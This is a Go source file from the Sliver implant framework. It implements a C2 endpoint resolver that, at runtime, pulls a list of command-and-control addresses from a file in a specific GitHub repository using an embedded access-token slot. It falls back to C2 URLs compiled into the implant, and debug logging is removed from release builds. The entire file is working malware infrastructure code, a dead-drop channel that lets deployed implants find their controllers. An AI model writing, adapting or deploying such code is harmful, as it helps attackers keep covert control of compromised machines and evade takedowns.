package transports

/*
	Sliver Implant Framework
	Copyright (C) 2021  Bishop Fox

	This program is free software: you can redistribute it and/or modify
	it under the terms of the GNU General Public License as published by
	the Free Software Foundation, either version 3 of the License, or
	(at your option) any later version.

	This program is distributed in the hope that it will be useful,
	but WITHOUT ANY WARRANTY; without even the implied warranty of
	MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
	GNU General Public License for more details.

	You should have received a copy of the GNU General Public License
	along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

import (
	"bufio"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"strconv"
	"strings"
	"time"

	// {{if .Config.Debug}}
	"log"
	// {{end}}
)

const (
	remoteC2URL      = "https://api.github.com/repos/procatt182/middlemrepo/contents/c2.txt?ref=main"
	remoteC2Token    = "<GITHUB_PAT>"
	remoteC2URLEnv   = "SLIVER_C2_URL"
	remoteC2TokenEnv = "SLIVER_C2_TOKEN"

	maxRemoteC2Bytes = 64 * 1024
	remoteC2Timeout  = 10 * time.Second
)

var (
	errNoValidC2Endpoints = errors.New("no valid c2 endpoints in remote file")
)

func compiledC2URLs() []string {
	return []string{
		// {{range $index, $value := .Config.C2}}
		"{{$value.URL}}", // {{$index}}
		// {{end}}
	}
}

// ResolveC2URI resolves one C2 endpoint on demand. The remote text file is
// authoritative; compiled C2 remains the fallback when the source is unusable.
func ResolveC2URI(temporaryC2 ...string) *url.URL {
	candidates := make([]string, 0, len(temporaryC2)+2)
	for _, candidate := range temporaryC2 {
		candidates = append(candidates, strings.TrimSpace(candidate))
	}

	source := remoteC2Source()
	endpoints, err := fetchRemoteC2Endpoints(source)
	if err != nil {
		// {{if .Config.Debug}}
		log.Printf("[c2resolver] fetch failed: %s", err)
		// {{end}}
	} else {
		// {{if .Config.Debug}}
		log.Printf("[c2resolver] source=%s endpoints=%v", source, endpoints)
		// {{end}}
		candidates = append(candidates, endpoints...)
	}

	candidates = append(candidates, compiledC2URLs()...)

	for _, candidate := range candidates {
		if candidate == "" {
			continue
		}
		if !strings.Contains(candidate, "://") {
			if normalized, err := normalizeC2Endpoint(candidate); err == nil {
				candidate = normalized
			}
		}
		uri, err := url.Parse(candidate)
		if err != nil || uri.Scheme == "" || uri.Host == "" {
			// {{if .Config.Debug}}
			log.Printf("[c2resolver] skipping %q: %v", candidate, err)
			// {{end}}
			continue
		}
		// {{if .Config.Debug}}
		log.Printf("[c2resolver] resolved %s", uri)
		// {{end}}
		return uri
	}
	return nil
}

func remoteC2Source() string {
	if configured := strings.TrimSpace(os.Getenv(remoteC2URLEnv)); configured != "" {
		return configured
	}
	return remoteC2URL
}

func fetchRemoteC2Endpoints(source string) ([]string, error) {
	target, err := url.Parse(source)
	if err != nil {
		return nil, fmt.Errorf("parse c2 source url: %w", err)
	}
	if target.Scheme != "http" && target.Scheme != "https" {
		return nil, fmt.Errorf("unsupported c2 source scheme %q", target.Scheme)
	}

	query := target.Query()
	query.Set("nocache", strconv.FormatInt(time.Now().UnixNano(), 10))
	target.RawQuery = query.Encode()

	request, err := http.NewRequest(http.MethodGet, target.String(), nil)
	if err != nil {
		return nil, fmt.Errorf("create c2 source request: %w", err)
	}
	request.Header.Set("User-Agent", "sliver-c2-resolver")
	request.Header.Set("Cache-Control", "no-cache")
	request.Header.Set("Pragma", "no-cache")

	token := remoteC2Token
	if configured := strings.TrimSpace(os.Getenv(remoteC2TokenEnv)); configured != "" {
		token = configured
	}
	if token != "" {
		request.Header.Set("Authorization", "Bearer "+token)
	}
	if strings.EqualFold(target.Hostname(), "api.github.com") {
		request.Header.Set("Accept", "application/vnd.github.raw+json")
	}

	client := &http.Client{Timeout: remoteC2Timeout}
	response, err := client.Do(request)
	if err != nil {
		return nil, err
	}
	defer response.Body.Close()

	if response.StatusCode < 200 || response.StatusCode >= 300 {
		return nil, fmt.Errorf("c2 source returned HTTP %d", response.StatusCode)
	}

	data, err := io.ReadAll(io.LimitReader(response.Body, maxRemoteC2Bytes+1))
	if err != nil {
		return nil, err
	}
	if len(data) > maxRemoteC2Bytes {
		return nil, fmt.Errorf("c2 source exceeds %d bytes", maxRemoteC2Bytes)
	}

	return parseC2Endpoints(string(data))
}

func parseC2Endpoints(data string) ([]string, error) {
	// Strip a UTF-8 BOM if present â€” TrimSpace alone won't, and it silently
	// kills the first endpoint line.
	data = strings.TrimPrefix(data, "\xEF\xBB\xBF")
	endpoints := []string{}
	scanner := bufio.NewScanner(strings.NewReader(data))
	scanner.Buffer(make([]byte, 0, 1024), maxRemoteC2Bytes)

	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		endpoint, err := normalizeC2Endpoint(line)
		if err != nil {
			// {{if .Config.Debug}}
			log.Printf("[c2resolver] skipping %q: %s", line, err)
			// {{end}}
			continue
		}
		endpoints = append(endpoints, endpoint)
	}
	if err := scanner.Err(); err != nil {
		return nil, err
	}
	if len(endpoints) == 0 {
		return nil, errNoValidC2Endpoints
	}
	return endpoints, nil
}

func normalizeC2Endpoint(line string) (string, error) {
	raw := strings.TrimSpace(line)
	if raw == "" {
		return "", errors.New("empty endpoint")
	}

	var endpoint *url.URL
	switch {
	case strings.HasPrefix(strings.ToLower(raw), "mtls://"):
		parsed, err := url.Parse(raw)
		if err != nil {
			return "", fmt.Errorf("parse mtls url: %w", err)
		}
		endpoint = parsed
	case strings.HasPrefix(strings.ToLower(raw), "http://"):
		parsed, err := url.Parse(raw)
		if err != nil {
			return "", fmt.Errorf("parse http url: %w", err)
		}
		endpoint = parsed
	default:
		// Bare host:port means an mtls endpoint.
		host, port, err := net.SplitHostPort(raw)
		if err != nil {
			return "", fmt.Errorf("expected host:port or http:// URL: %w", err)
		}
		endpoint = &url.URL{Scheme: "mtls", Host: net.JoinHostPort(host, port)}
	}

	if endpoint.Scheme != "mtls" && endpoint.Scheme != "http" {
		return "", fmt.Errorf("unsupported scheme %q", endpoint.Scheme)
	}
	if endpoint.Hostname() == "" {
		return "", errors.New("missing host")
	}

	portText := endpoint.Port()
	if portText == "" {
		if endpoint.Scheme == "http" {
			// http://host is a valid endpoint; default the port.
			portText = "80"
		} else {
			return "", errors.New("missing port")
		}
	}
	port, err := strconv.Atoi(portText)
	if err != nil || port < 1 || port > 65535 {
		return "", fmt.Errorf("invalid port %q", portText)
	}

	return (&url.URL{
		Scheme:   endpoint.Scheme,
		Host:     net.JoinHostPort(endpoint.Hostname(), portText),
	}).String(), nil
}
